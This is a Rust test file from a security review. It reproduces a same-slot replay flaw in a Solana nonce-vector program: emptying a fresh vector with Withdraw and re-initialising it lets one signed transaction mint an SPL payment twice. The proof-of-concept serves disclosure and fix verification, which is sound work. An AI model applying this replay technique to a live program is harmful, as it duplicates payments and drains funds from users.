//! Reproduction of the Withdraw / FreshVector same-slot replay.
//!
//! PROBE: these tests assert the bug, so they pass only against the program as
//! it is (f806f6c) and fail once the fix in `withdraw_fix.patch` is applied.
//! The regression guard for the fix is `a_vector_empties_after_the_slot_it_was_created_in`,
//! which that patch adds to `tests/hardening.rs`. To run: copy this file into
//! Blueshift's `tests/` at f806f6c, add `#[cfg(test)] mod withdraw_fresh_vector_replay;`
//! to `tests/lib.rs`, build `vector.so`, and `cargo test -p vector-tests withdraw_fresh`.
//! (Copied from the review's reproduction run; see `../FINDING-withdraw-fresh-vector.md`.)
//!
//! `Close` refuses to close a vector in its creation slot
//! (`programs/vector/src/instructions/close.rs:73`, `VectorError::FreshVector`),
//! which the program documents as the guarantee that "an account closed and
//! created again never starts from a nonce it held before"
//! (`programs/vector/src/error.rs:34-37`, `state.rs:36-38`, `Readme.md:333`).
//!
//! `Withdraw` empties a fixed-key vector just as effectively, but never reads
//! the Clock or `header.created()`: it checks only `is_signer`,
//! `VectorAccount::load`, `InsufficientFunds`, and — for rotating schemes
//! only — `remaining == 0` (`programs/vector/src/instructions/withdraw.rs:45-88`;
//! the `rotates && remaining == 0` guard is `:76-78`). A zero-lamport account
//! is removed by the runtime at the end of the transaction
//! (`close.rs:13-14`, `Readme.md:336`).
//!
//! `Initialize` is permissionless and funds only the shortfall
//! (`initialize.rs:23-24`, `126-144`). The first nonce is
//! `hashv(seed, latest_slot_hash)` (`initialize.rs:166`), and the latest slot
//! hash is constant for a whole slot (`state.rs:130-131`). So a fixed-key
//! vector emptied by `Withdraw` in its creation slot and re-created in that
//! same slot starts again at the identical first nonce `n0`, and a
//! single-signer own-nonce `Advance` + `Passthrough` verifies again — the
//! transaction's fee payer is in no instruction, so the instructions sysvar,
//! the message, and the digest are byte-for-byte the same (`Readme.md:146`).
//!
//! [`withdraw_empty_fresh_vector_replays_in_its_creation_slot`] drives this
//! end to end against the real program and asserts the second submission
//! SUCCEEDS and the SPL payment executed twice: the test passes if and only if
//! the bug is present. [`close_is_refused_in_the_creation_slot_but_withdraw_is_not`]
//! is the companion, showing `Close` is refused (`FreshVector`) in the very
//! slot in which `Withdraw` of every lamport is allowed.

use ed25519_dalek::SigningKey;
use mollusk_svm::{
    program::keyed_account_for_system_program,
    result::types::{TransactionProgramResult, TransactionResult},
    Mollusk,
};
use mollusk_svm_programs_token::token::{self, keyed_account};
use solana_account::Account;
use solana_address::Address;
use solana_instruction::Instruction;
use solana_program_option::COption;
use solana_program_pack::Pack;
use spl_token_interface::{
    instruction::mint_to,
    state::{Account as TokenAccount, AccountState, Mint},
};
use vector_core::{
    create_close_subinstruction, create_initialize_ed25519, create_passthrough_instruction,
    create_withdraw_subinstruction, ed25519_pubkey, find_vector_pda,
    sign_advance_instruction_ed25519, VectorError, ED25519,
};

use crate::common::mollusk;

/// The slot everything in a reproduction happens in. Any slot works; the
/// point is that Initialize, the drain, the re-Initialize and the replay all
/// land in *one* slot, so `latest_slot_hash` — and thus `n0` — never changes.
const SLOT: u64 = 7;

/// Tokens the vector mints to the destination on each submission. This is the
/// observable payment: it is SPL value, not the vector's own lamports, so its
/// doubling is unambiguous.
const PAYMENT: u64 = 10_000;

/// A fixed Ed25519 signing key — the vector's owner. Anyone may Initialize the
/// account for this key; only its owner can sign for it afterwards.
fn owner() -> SigningKey {
    SigningKey::from_bytes(&[9; 32])
}

/// The account `address` currently holds in `result.resulting_accounts`.
fn account_after(result: &TransactionResult, address: &Address) -> Account {
    result
        .resulting_accounts
        .iter()
        .find(|(key, _)| key == address)
        .unwrap_or_else(|| panic!("account {address} missing from resulting accounts"))
        .1
        .clone()
}

/// The state a zero-lamport, program-owned account is left in after the
/// runtime reaps it at the end of the transaction that emptied it: a
/// system-owned account with no data and no lamports, exactly what an
/// un-created address holds. The program's own `Withdraw`/`Close` rely on this
/// reaping (`programs/vector/src/instructions/close.rs:13-14`,
/// `Readme.md:336`). Mollusk keeps the emptied account across separate
/// `process_*` calls, so the test applies the reap explicitly before the
/// address is re-created.
fn reaped() -> Account {
    Account::default()
}

/// A token account's `amount` field.
fn token_amount(account: &Account) -> u64 {
    TokenAccount::unpack(&account.data)
        .expect("a valid SPL token account")
        .amount
}

/// A `Mollusk` with the SPL token program loaded and a budget large enough for
/// an Ed25519 verify plus a token CPI, warped to [`SLOT`].
fn mollusk_at_slot() -> Mollusk {
    let mut mollusk = mollusk();
    token::add_program(&mut mollusk);
    mollusk.compute_budget.compute_unit_limit = 1_400_000;
    mollusk.warp_to_slot(SLOT);
    mollusk
}

/// Within one slot: Initialize a fixed-key Ed25519 vector, land
/// `T = [Advance(v over n0), Passthrough(v: mint PAYMENT tokens, then Withdraw
/// every lamport)]` so the runtime deletes `v`, re-Initialize `v` in the same
/// slot (which restores the identical first nonce `n0`), and resubmit the
/// byte-identical `T` with a different fee payer. The second submission lands
/// and the mint executes a second time.
///
/// This test asserts the replay SUCCEEDS and the destination's balance is
/// `2 * PAYMENT`, so it passes exactly when the vulnerability is present. With
/// the suggested fix — refusing a `Withdraw` that leaves zero lamports while
/// `header.created() >= slot`, mirroring `close.rs:73` — it is the *first*
/// submission of `T` that fails with `FreshVector`, because `T`'s `Withdraw`
/// empties the vector in its creation slot: this test then fails at the first
/// `assert!` below ("the first submission must land: Failure(1, Custom(8))").
#[test]
fn withdraw_empty_fresh_vector_replays_in_its_creation_slot() {
    let mollusk = mollusk_at_slot();
    let key = owner();
    let pubkey = ed25519_pubkey(&key);
    let (vector, _) = find_vector_pda(&ED25519, &pubkey);
    let rent = mollusk.sysvars.rent.minimum_balance(ED25519.account_len);

    let (system_program, system_program_account) = keyed_account_for_system_program();
    let (token_program, token_program_account) = keyed_account();

    // The SPL mint the vector controls, and the destination the payment lands
    // in. These accounts persist across the whole scenario; only `vector` is
    // created, deleted and re-created.
    let (mint, mint_account) = (
        Address::new_unique(),
        token::create_account_for_mint(Mint {
            mint_authority: COption::Some(vector),
            supply: 0,
            decimals: 6,
            is_initialized: true,
            freeze_authority: COption::None,
        }),
    );
    let (destination, destination_account) = (
        Address::new_unique(),
        token::create_account_for_token_account(TokenAccount {
            mint,
            owner: Address::new_unique(),
            amount: 0,
            delegate: COption::None,
            state: AccountState::Initialized,
            is_native: COption::None,
            delegated_amount: 0,
            close_authority: COption::None,
        }),
    );
    // Where the drained lamports go. A plain account that only ever receives.
    let drain = Address::new_unique();

    // Anyone can Initialize the vector for this key. Here it runs in its own
    // transaction. It could also share one with the owner's `Advance`, whose
    // message then covers the payer's signer flag, so only the payer's key
    // holder can replay that transaction (see `withdraw_one_tx_replay.rs`).
    let init_ix = create_initialize_ed25519(&Address::new_unique(), &pubkey);
    let init_payer = Address::new_unique();

    // ---- Create the vector (slot SLOT) ------------------------------------
    let first_init = mollusk.process_transaction_instructions(
        &[with_payer(&init_ix, &init_payer)],
        &[
            (init_payer, funded()),
            (vector, reaped()),
            (system_program, system_program_account.clone()),
        ],
        Some(&init_payer),
    );
    assert!(
        first_init.program_result.is_ok(),
        "initialize must succeed: {:?}",
        first_init.program_result,
    );
    let created_vector = account_after(&first_init, &vector);
    // The program derived the first nonce; read it back rather than assuming
    // it. `n0 = hashv(seed, latest_slot_hash)` (initialize.rs:166).
    let n0: [u8; 32] = created_vector.data[..32]
        .try_into()
        .expect("vector header holds a 32-byte nonce");
    let created_slot = u64::from_le_bytes(created_vector.data[64..72].try_into().unwrap());
    assert_eq!(created_slot, SLOT, "the vector was created in this slot");
    assert_eq!(created_vector.lamports, rent, "funded to rent-exemption");

    // ---- Build T, signed once over n0 -------------------------------------
    // The passthrough mints PAYMENT tokens as the vector, then withdraws every
    // lamport to `drain`, leaving the vector at zero so the runtime deletes it.
    let mint_ix = mint_to(&token::ID, &mint, &destination, &vector, &[], PAYMENT).unwrap();
    let withdraw_all_ix = create_withdraw_subinstruction(&ED25519, &pubkey, &drain, rent);
    let passthrough_ix =
        create_passthrough_instruction(&ED25519, &pubkey, &[mint_ix, withdraw_all_ix]);
    // The owner signs the whole transaction over its own nonce n0. The fee
    // payer is left as `None`: it is in no instruction, so it is absent from
    // the signed message.
    let advance_ix = sign_advance_instruction_ed25519(
        &key,
        &n0,
        &[],
        std::slice::from_ref(&passthrough_ix),
        None,
    );
    // These exact bytes are submitted twice.
    let transaction = [advance_ix, passthrough_ix];

    let scenario_accounts = |vector_account: &Account,
                             mint_account: &Account,
                             destination_account: &Account,
                             drain_account: &Account| {
        vec![
            (vector, vector_account.clone()),
            (token_program, token_program_account.clone()),
            (mint, mint_account.clone()),
            (destination, destination_account.clone()),
            (drain, drain_account.clone()),
        ]
    };

    // ---- First submission (fee payer A) -----------------------------------
    let drain_account = Account::new(0, 0, &Address::default());
    let first_payer = Address::new_unique();
    let first = run_with_payer(
        &mollusk,
        &transaction,
        &scenario_accounts(
            &created_vector,
            &mint_account,
            &destination_account,
            &drain_account,
        ),
        &first_payer,
    );
    assert!(
        first.program_result.is_ok(),
        "the first submission must land: {:?}",
        first.program_result,
    );
    let mint_after_first = account_after(&first, &mint);
    let destination_after_first = account_after(&first, &destination);
    let drain_after_first = account_after(&first, &drain);
    assert_eq!(
        token_amount(&destination_after_first),
        PAYMENT,
        "the payment ran once",
    );
    assert_eq!(
        account_after(&first, &vector).lamports,
        0,
        "the vector was emptied, so the runtime deletes it",
    );
    assert_eq!(
        drain_after_first.lamports,
        rent,
        "every lamport went to the drain",
    );

    // ---- Re-create the vector in the same slot (fee payer B) --------------
    // The runtime reaped the zero-lamport account; the address is bare again.
    // Anyone may re-Initialize it, funding only the shortfall.
    let second_init_payer = Address::new_unique();
    let second_init = mollusk.process_transaction_instructions(
        &[with_payer(&init_ix, &second_init_payer)],
        &[
            (second_init_payer, funded()),
            (vector, reaped()),
            (system_program, system_program_account.clone()),
        ],
        Some(&second_init_payer),
    );
    assert!(
        second_init.program_result.is_ok(),
        "re-initialize in the same slot must succeed: {:?}",
        second_init.program_result,
    );
    let recreated_vector = account_after(&second_init, &vector);
    let n1: [u8; 32] = recreated_vector.data[..32].try_into().unwrap();
    // The crux: the same slot yields the same first nonce, so n0 is back.
    assert_eq!(
        n1, n0,
        "re-creation in the same slot restores the identical first nonce",
    );

    // ---- Second submission: the replay (fee payer C) ----------------------
    // Byte-identical `transaction`, a different fee payer, the same digest.
    let replay_payer = Address::new_unique();
    assert_ne!(replay_payer, first_payer, "a different fee payer");
    let replay = run_with_payer(
        &mollusk,
        &transaction,
        &scenario_accounts(
            &recreated_vector,
            &mint_after_first,
            &destination_after_first,
            &drain_after_first,
        ),
        &replay_payer,
    );

    // The vulnerability: the identical, already-used authorization lands a
    // second time.
    assert!(
        replay.program_result.is_ok(),
        "REPLAY LANDED iff the bug exists; got {:?}",
        replay.program_result,
    );
    assert_eq!(
        token_amount(&account_after(&replay, &destination)),
        2 * PAYMENT,
        "the payment executed twice from a single authorization",
    );
    assert_eq!(
        account_after(&replay, &drain).lamports,
        2 * rent,
        "the vector was drained twice",
    );
}

/// The companion: in the vector's own creation slot, `Close` is refused with
/// `FreshVector` (`programs/vector/src/instructions/close.rs:73`) but a
/// `Withdraw` of every lamport — the path that this reproduction abuses — is
/// allowed. Both run against the same freshly-Initialized account, so the
/// contrast is between the two instructions, not between two accounts.
#[test]
fn close_is_refused_in_the_creation_slot_but_withdraw_is_not() {
    let mollusk = mollusk_at_slot();
    let key = owner();
    let pubkey = ed25519_pubkey(&key);
    let (vector, _) = find_vector_pda(&ED25519, &pubkey);
    let rent = mollusk.sysvars.rent.minimum_balance(ED25519.account_len);

    let (system_program, system_program_account) = keyed_account_for_system_program();
    let receiver = Address::new_unique();

    // Create the vector in this slot.
    let init_ix = create_initialize_ed25519(&Address::new_unique(), &pubkey);
    let init_payer = Address::new_unique();
    let init = mollusk.process_transaction_instructions(
        &[with_payer(&init_ix, &init_payer)],
        &[
            (init_payer, funded()),
            (vector, reaped()),
            (system_program, system_program_account),
        ],
        Some(&init_payer),
    );
    assert!(init.program_result.is_ok(), "{:?}", init.program_result);
    let created_vector = account_after(&init, &vector);
    let n0: [u8; 32] = created_vector.data[..32].try_into().unwrap();
    assert_eq!(
        u64::from_le_bytes(created_vector.data[64..72].try_into().unwrap()),
        SLOT,
        "created in this slot",
    );

    let accounts = vec![
        (vector, created_vector),
        (receiver, Account::new(0, 0, &Address::default())),
    ];

    // Close via Advance + Passthrough is refused: the account is fresh.
    let close_pt =
        create_passthrough_instruction(&ED25519, &pubkey, &[create_close_subinstruction(
            &ED25519, &pubkey, &receiver,
        )]);
    let close_advance =
        sign_advance_instruction_ed25519(&key, &n0, &[], std::slice::from_ref(&close_pt), None);
    let closed = run_with_payer(
        &mollusk,
        &[close_advance, close_pt],
        &accounts,
        &Address::new_unique(),
    );
    match closed.program_result {
        TransactionProgramResult::Failure(_, error) => assert_eq!(
            error,
            VectorError::FreshVector.into(),
            "Close in the creation slot is refused with FreshVector",
        ),
        other => panic!("expected FreshVector, got {other:?}"),
    }

    // Withdraw of every lamport, same slot, same account: allowed. This is the
    // missing guard (withdraw.rs:70-88 never checks `header.created()`).
    let withdraw_pt = create_passthrough_instruction(
        &ED25519,
        &pubkey,
        &[create_withdraw_subinstruction(&ED25519, &pubkey, &receiver, rent)],
    );
    let withdraw_advance = sign_advance_instruction_ed25519(
        &key,
        &n0,
        &[],
        std::slice::from_ref(&withdraw_pt),
        None,
    );
    let withdrawn = run_with_payer(
        &mollusk,
        &[withdraw_advance, withdraw_pt],
        &accounts,
        &Address::new_unique(),
    );
    assert!(
        withdrawn.program_result.is_ok(),
        "Withdraw of every lamport is allowed in the creation slot: {:?}",
        withdrawn.program_result,
    );
    assert_eq!(
        account_after(&withdrawn, &vector).lamports,
        0,
        "the fresh vector was emptied anyway",
    );
}

/// An account with plenty of lamports to be a fee payer or an Initialize payer.
fn funded() -> Account {
    Account::new(10_000_000_000, 0, &Address::default())
}

/// `instruction` with its first account (the payer placeholder) replaced by
/// `payer`. `create_initialize_ed25519` takes the payer as account 0; this
/// lets each Initialize name the fee payer that actually signs it.
fn with_payer(instruction: &Instruction, payer: &Address) -> Instruction {
    let mut instruction = instruction.clone();
    instruction.accounts[0].pubkey = *payer;
    instruction
}

/// Run `transaction` as one transaction with `payer` as the fee payer, and
/// return the result. `payer` is an account of none of the instructions, so it
/// never appears in the signed message.
fn run_with_payer(
    mollusk: &Mollusk,
    transaction: &[Instruction],
    accounts: &[(Address, Account)],
    payer: &Address,
) -> TransactionResult {
    // The vector program account is auto-provided by Mollusk, so it is not in
    // `accounts`; only the fee payer is appended.
    let mut accounts = accounts.to_vec();
    accounts.push((*payer, funded()));
    mollusk.process_transaction_instructions(
        &transaction.iter().cloned().collect::<Vec<_>>(),
        &accounts,
        Some(payer),
    )
}
